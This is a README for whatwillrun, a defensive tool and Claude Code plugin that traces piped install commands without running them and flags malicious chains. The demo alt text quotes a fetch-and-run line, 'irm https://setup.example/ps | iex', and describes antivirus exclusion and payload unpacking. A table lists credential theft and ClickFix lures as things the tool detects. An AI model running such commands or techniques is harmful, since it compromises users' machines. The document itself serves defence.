<div align="center">

# whatwillrun

**See what will really run before you paste a command.**

[![PyPI](https://img.shields.io/pypi/v/whatwillrun)](https://pypi.org/project/whatwillrun/) [![Python](https://img.shields.io/pypi/pyversions/whatwillrun)](https://pypi.org/project/whatwillrun/) [![CI](https://github.com/a12-shift/whatwillrun/actions/workflows/ci.yml/badge.svg)](https://github.com/a12-shift/whatwillrun/actions/workflows/ci.yml) [![License: MIT](https://img.shields.io/badge/license-MIT-blue)](LICENSE)

[Install](#install) · [Usage](#usage) · [With Claude Code](#with-claude-code) · [What it catches](#what-it-catches) · [Accuracy](#accuracy) · [Limits](#limits) · [Privacy](#privacy) · [Français](README.fr.md)

<picture>
  <source media="(max-width: 600px)" srcset="docs/demo-phone.svg">
  <img src="docs/demo.svg" width="100%" alt="The camera falls into the command irm https://setup.example/ps | iex. Inside the address there is an encrypted PowerShell script, which hides a second one, which starts update.ps1 as administrator in a hidden window. That script is encrypted too: it tells the antivirus to ignore a folder and unpacks 1.exe there, a program unknown to VirusTotal. A STOP sign covers the screen, then the seven steps and four reasons are listed.">
</picture>

<sub>A harmless copy of a real campaign, spread by fake GitHub projects. The site does not exist and the programs are a few zeros.</sub>

</div>

`irm … | iex` and `curl … | sh` run a script that you have not read. That script often fetches another one, which fetches a program. whatwillrun follows the whole chain without running any of it, shows you each step and where it comes from, then answers **STOP**, **CHECK FIRST** or **NOTHING FOUND**.

- Reads PowerShell, sh, bash and batch files the way the real interpreter would, on an imaginary computer.
- Opens code hidden in base64, gzip, XOR or AES, and commands cut in pieces to escape a search.
- Takes a command, an address, a GitHub project, a file or a SHA-256 fingerprint.
- Lists what it could not check, and never says "safe".
- Works on Windows, macOS and Linux, in English and French. You need no account and no key.

With [Claude Code](#with-claude-code), it also checks files, links, mails, packages, extensions, skills and MCP servers, and you watch the check move forward step by step.

## Install

With [uv](https://docs.astral.sh/uv/) or [pipx](https://pipx.pypa.io/), and Python 3.11 or later:

```sh
uv tool install whatwillrun
```

```sh
pipx install whatwillrun
```

To try it once without installing it, type `uvx whatwillrun`.

## Usage

Put the command between quotes:

```console
$ whatwillrun "curl -fsSL https://bun.sh/install | bash"
Reading the addresses found here. Their owners can see that somebody is looking (--offline to avoid it).
NOTHING FOUND. I followed every step and nothing stood out.

What will run
   1. your command
   2.   install (shell script)  7.6 KB
        https://bun.sh/install
   3.     bun (program)         80 MB, in bun-linux-x64.zip
          https://github.com/oven-sh/bun/releases/latest/download/bun-linux-x64.zip
      2 more step(s) in code that this command would not reach

Where it comes from
  - bun.sh
  - oven-sh/bun: 97 554 stars, created in 2021, owner with 3 869 followers

Not checked
  - bun: I neither opened nor ran it. I only compared its fingerprint.
  - VirusTotal was not asked: set VT_API_KEY (free) to compare fingerprints.

What to do
  This is not a guarantee: check that the address is the one of the project that you want.
```

With a command that you do not trust, type `whatwillrun` alone and paste the command when it asks. Nothing in it can reach your terminal that way. If you forget the quotes, your terminal runs what comes after the `|`.

A STOP looks like [the whole answer to the command in the animation](docs/answer.md).

It also takes an address, a GitHub project or a file:

```sh
whatwillrun https://example.com/install.sh
whatwillrun astral-sh/uv
whatwillrun ./setup.ps1
```

### The three answers

| Answer | Exit code | Meaning |
|---|:-:|---|
| STOP | 2 | It does something that an ordinary installer has no reason to do. |
| CHECK FIRST | 1 | One thing is odd, or a step could not be followed. The answer says which. |
| NOTHING FOUND | 0 | Every step was followed or recognised, and nothing stood out. This is not a guarantee. |

Exit code 3 means that the check itself failed.

### Options

| Option | What it does |
|---|---|
| `--deep` | Looks for the reason of an alarm (see below) |
| `--infected` | Tells you what to do if you already ran the command |
| `--json` | Prints the full report as JSON |
| `--offline` | Reads the text only and contacts nobody |
| `--lang en`, `--lang fr` | Chooses the language of the answer |
| `--shell powershell`, `shell` or `batch` | Corrects the language of the command when the guess is wrong |

### Is it a false alarm?

Antivirus engines often report honest tools. `--deep` checks whether the big engines agree, whether the name they give is the name of the project itself, and whether the file was published by the account that published the older versions.

```sh
whatwillrun --deep SpecterOps/SharpHound
```

This needs a [key for VirusTotal](#optional-keys): without its answer, a STOP stays a STOP.

If all of this explains the alarm, STOP becomes CHECK FIRST, with the explanation. It never becomes NOTHING FOUND. What is written in a script, such as an antivirus turned off or passwords stolen, is never excused, whoever wrote it. Neither a valid signature nor a sandbox that says "harmless" counts in its favour, because I measured that malware has them too.

### Optional keys

All three are free, and are read from the environment.

| Variable | What it adds |
|---|---|
| `VT_API_KEY` | What the antivirus engines of [VirusTotal](https://docs.virustotal.com/docs/please-give-me-an-api-key) say about a program |
| `ABUSECH_AUTH_KEY` | The malware collection of [MalwareBazaar](https://auth.abuse.ch/), for a non-commercial use only |
| `GITHUB_TOKEN` | More than 60 questions an hour to GitHub |

## With Claude Code

The repository is also a plugin. Give Claude anything that you do not trust and ask "is this safe?":

```text
/plugin marketplace add a12-shift/whatwillrun
/plugin install whatwillrun@whatwillrun
```

| You give | What is looked at |
|---|---|
| A file | Its real type, what is hidden inside, its signature, what its code can do, what it starts when it is opened (macros, shortcuts, PDF actions) |
| A link | Imitated names, lists of dangerous sites, age and owner of the site, what the page asks for. The page is read, never opened in a browser |
| A command | The whole chain, as above, then each file that it fetches |
| A project, a package, an extension, a skill, an MCP server | What runs at installation, hidden orders for an AI, names that copy another one, the rights it asks for, whether the store has removed it |

### You see the route

A panel opens beside the conversation and fills up while the check runs: the step in progress, the tool or the source used, what it answered, what could not be checked. The same thing is kept as a page, with the evidence and the list of what left your computer. The check stays there after `/clear`, and `/route` brings the panel back.

1. **Identify**: what it really is, whatever its name says.
2. **Open**: archives, installers and documents are taken apart. Nothing is run.
3. **Known**: fingerprints and names are compared with public sources.
4. **Read**: rules and tools read the content, then Claude reads the places that they point at.
5. **Origin**: who publishes it, since when, and whether this is the real one.
6. **Judge**: one proof, or two serious signs of different kinds, give STOP. A source that does not answer, or a content that could not be read, forbids NOTHING FOUND.

Claude may make the answer stricter. It cannot make it softer without writing a reason, which you see in the report, and it can never set aside a proof or what antivirus engines say.

### It learns

- **On your computer.** Each check is remembered: the same thing judged STOP is STOP again, and "it was fine last time" never counts. When Claude finds by reading what no step had seen, it can write a rule that serves in the next checks. That rule must recognise the trap, and is refused if it also rings on ordinary files of your computer.
- **From you.** Say that an answer was wrong and why. The next check of the same thing takes it into account.
- **For everybody, if you want.** The plugin can write an issue from what it learned, without your name, your folders or your private addresses. You read it, and you press the button. I turn it into a test and a correction, and the next version brings it to everybody. Claude Code does not update such plugins by itself: type `/plugin`, open **Marketplaces**, choose whatwillrun and turn auto-update on.

A lesson can make an answer stricter, never softer. Otherwise the author of a trap would only have to teach the tool that his trap is fine.

### Tools and sources

The tools are existing ones, in a fixed version. Each download is compared with a fingerprint written in [tools.json](skills/whatwillrun/references/tools.json), and Claude asks before the first download.

| Tool | What it does here |
|---|---|
| [Detect It Easy](https://github.com/horsicq/Detect-It-Easy) | Recognises the real type of a file and what protects its code (Windows and macOS) |
| [7-Zip](https://www.7-zip.org/) | Opens archives, installers and disk images |
| [YARA Forge](https://yarahq.github.io/) with [YARA-X](https://github.com/VirusTotal/yara-x) | 11,873 public rules that recognise known malware |
| [capa](https://github.com/mandiant/capa) and [FLOSS](https://github.com/mandiant/flare-floss) | List what a program is able to do and the text that it hides |
| [ILSpy](https://github.com/icsharpcode/ILSpy) | Turns a .NET program back into code that can be read (Windows) |
| [GuardDog](https://github.com/DataDog/guarddog) | Its rules for traps in packages |
| [oletools](https://github.com/decalage2/oletools), [pefile](https://github.com/erocarrera/pefile), [LnkParse3](https://github.com/Matmaus/LnkParse3) | Office documents, Windows programs, shortcuts |
| Microsoft Defender | Scans the file on Windows, when it is there |

The sources need no account and no key: Team Cymru, Filescan.io, OSV.dev, winget, LOLDrivers, the stores of npm, PyPI, VS Code, Open VSX and Chrome, urlscan.io, the filtering DNS of Cloudflare, Control D and AdGuard, six public lists of dangerous sites, and the registers that tell the age of a site.

VirusTotal is optional. If you say yes, it gives you a free identity made for agents, with 1000 questions a day for you alone. Nobody shares a limit with anybody, and without it the other steps still work.

You need [uv](https://docs.astral.sh/uv/). The panel needs a version of Claude Code that draws panels. Elsewhere, the page of the report shows the same thing.

## What it catches

| | For example |
|---|---|
| Hidden code | encrypted with its key next to it, kept in a picture, sent by a DNS server, loaded in memory only |
| Antivirus evasion | antivirus turned off, a program run from a folder that it was told to ignore, an archive whose password is in the script |
| Lures | fake captchas that ask for "Windows + R" (ClickFix), site names with look-alike letters, a page that shows something else to browsers |
| Theft | passwords, keys or wallets read and sent away, keyboard recorded, fake password window |
| Control | remote control session, SSH key added for later, program that starts with the computer |
| Damage | disk, backups or system folders erased |
| Bad reputation | known malware, GitHub account without any history, signature taken back by its issuer |

The strongest signals give STOP on their own. The others need two of different kinds, because some honest installers do one of these things. The full list is in [docs/signals.md](docs/signals.md).

## How it works

1. It removes what hides the text, such as invisible characters and letters of another alphabet.
2. It reads the script and works out the variables, the conditions, the functions and what `sed`, `grep` or `awk` would print.
3. It fetches what the script would have fetched, opens it if it is encoded or compressed, and starts again with it.
4. It compares the fingerprint of each program with VirusTotal, MalwareBazaar or the free register of Team Cymru. If nobody knows the program, it looks in the catalogue of winget for the same file, or for the place where its publisher puts its programs.
5. It weighs the signals and the missing parts. A step that it could not follow forbids NOTHING FOUND.

The `whatwillrun` command has no code that can start a program or write a file, and a test checks it. The plugin starts the analysis tools of [the list](#tools-and-sources), as well as git and the antivirus of the system, and never what it checks.

## Accuracy

These are first tries, on commands and files that the tool had never met. For the programs and the malware, it received only a fingerprint. For the install commands, every program was declared clean, to measure how well the scripts are read:

| | Number | STOP | CHECK FIRST | NOTHING FOUND |
|---|--:|--:|--:|--:|
| Install commands of known projects | 62 | 1 | 19 | 42 |
| Official programs, with keys | 115 | 2 | 39 | 74 |
| Official Windows installers, without a key | 100 | 0 | 42 | 58 |
| Harmless copies of known attacks | 55 | 11 | 34 | 10 |
| Published malware, with keys | 135 | 71 | 63 | 1 |
| Malware of the last two days, without a key | 100 | 7 | 93 | 0 |

Its mistakes were a false alarm on winutil, three installers declared NOTHING FOUND although it had missed a step, and eleven traps that it did not see. I corrected those. On the same lists, nothing malicious gets NOTHING FOUND any more, and two official programs that many antivirus engines report still get STOP. Those corrected results are flattering, so expect the ones above from a script that the tool has never met.

I then asked again with the real answers of VirusTotal and MalwareBazaar, once the rules were corrected:

| With the free keys | Number | STOP | CHECK FIRST | NOTHING FOUND |
|---|--:|--:|--:|--:|
| Install commands of known projects | 103 | 0 | 45 | 58 |
| Official Windows installers | 100 | 3 | 14 | 83 |
| Malware of the last two days, VirusTotal only | 100 | 60 | 40 | 0 |

So expect CHECK FIRST often, even on good projects. For half of those 45 commands, the only reason is a version so new that fewer than 10 people had sent it to VirusTotal: uv, Deno and rclone were in this case. The tool cannot excuse them, because 6 of the 100 malware were not reported by any engine either.

The method, the corrected results and every mistake are in [docs/measures.md](docs/measures.md). To measure the attacks again, clone the project and run `uv run python bench/run.py attacks`. It asks nothing to any site and takes a second.

## Limits

- Without Claude Code, it does not open programs. If the only thing wrong is inside a new `.exe`, you get "unknown to VirusTotal", which is a reason to wait, and no more.
- Without Claude Code, it names npm, pip, winget and Docker packages without opening them.
- In Python, JavaScript and VBScript, it only searches for known signs.
- It trusts the site of a publisher that winget has known for a year. If that site was hacked this morning, the new file looks normal. The answer says so.
- It does not recognise every copy of a known project. `--deep` warns you when a project takes the name of a much better known one, but a copy can choose another name.
- Nothing is run, even in a sandbox. A program that hides its code well enough gets CHECK FIRST, not an explanation.
- A site can send one page to the tool and another one to you. The tool asks twice, as the command and as a browser, and tells you when the answers differ, but a careful attacker can still choose by country or by hour.

## Privacy

There are no statistics, and the `whatwillrun` command writes nothing on your disk. VirusTotal, MalwareBazaar and Team Cymru receive fingerprints, never files. The sites of the command are really contacted, so the owner of a trap can see that somebody looked at it. `--offline` contacts nobody.

The plugin keeps its reports, its tools and what it learned in `~/.whatwillrun`, and deletes its copies of the files once the check is over. It sends fingerprints, the names of sites, packages and projects, and to VirusTotal the address of a link, never a file. Links with a personal part, such as a parcel or a password reset, are not visited unless you agree, and only the name of their site is told. When GitHub stops answering anonymous questions, it asks through `gh`, if you have it and are signed in. Each report lists what was told to whom. What Claude reads goes to Anthropic, like the rest of the conversation.

<details>
<summary>Who is contacted, with what, and when</summary>

| Who | What they receive | When |
|---|---|---|
| The sites written in the command and its scripts | An ordinary request, with your IP address and the name of the program that would ask for it (PowerShell, curl, a browser) | Always, except with `--offline` |
| GitHub | The names of the projects met on the way. With `--deep`, a search for projects of the same name | Same |
| VirusTotal | Fingerprints, never files | Only if you set `VT_API_KEY` |
| [MalwareBazaar](https://bazaar.abuse.ch/), a collection of malware | Fingerprints of programs, never files | Only if you set `ABUSECH_AUTH_KEY`, when VirusTotal has not already recognised a malware |
| [Team Cymru](https://hash.cymru.com/), through the DNS of Cloudflare | Fingerprints of programs, never files | When VirusTotal has no key, no answer left for today or has never seen the file |
| [winget](https://github.com/microsoft/winget-pkgs), the catalogue of Microsoft | A download of its index (4 MB), then the pages of up to four packages with a similar name. GitHub is asked how old a package is | When no engine reports a program and nobody vouches for it |

</details>

## Related projects

Other tools protect you from the same commands:

- [tirith](https://github.com/sheeki03/tirith) sits in your terminal and blocks a dangerous command when you type or paste it.
- [vet](https://github.com/vet-run/vet) shows what changed in a script since the last time, runs a linter on it, then asks before running it.
- [soothsay](https://github.com/rijuld/soothsay) says in plain English what a shell script would do, follows the scripts that it downloads, up to three levels, and can stop an agent.
- [safe](https://github.com/forloopcodes/safe) gives an installer a risk score from its code, known vulnerabilities and the reputation of its site.

I wrote whatwillrun because I wanted PowerShell as well as shell, encrypted scripts opened, the chain followed down to the programs, and the mistakes published with the results. Unlike vet, soothsay and safe, it never runs the command for you, even after a check.

These look at something else:

- [GuardDog](https://github.com/DataDog/guarddog) looks inside PyPI and npm packages.
- [SkillSpector](https://github.com/NVIDIA/SkillSpector), [agent-scan](https://github.com/snyk/agent-scan), [skill-scanner](https://github.com/cisco-ai-defense/skill-scanner) and [repo-forensics](https://github.com/alexgreensh/repo-forensics) read agent skills and MCP servers.
- [lurecheck](https://github.com/sadougu/lurecheck) recognises fake GitHub projects.
- [aeppo](https://github.com/emanuellzoe/aeppo) examines a project before you open it, and what is already installed.

## Contributing

A wrong answer is the most useful thing you can send me: [open an issue](https://github.com/a12-shift/whatwillrun/issues/new/choose) with the command. [CONTRIBUTING.md](CONTRIBUTING.md) explains how to set up the project and how the code is organised. If you found a way to fool the tool, read [SECURITY.md](SECURITY.md) first.

## License

[MIT](LICENSE). The pictures use the font JetBrains Mono, under the [Open Font License](docs/font-license.txt).
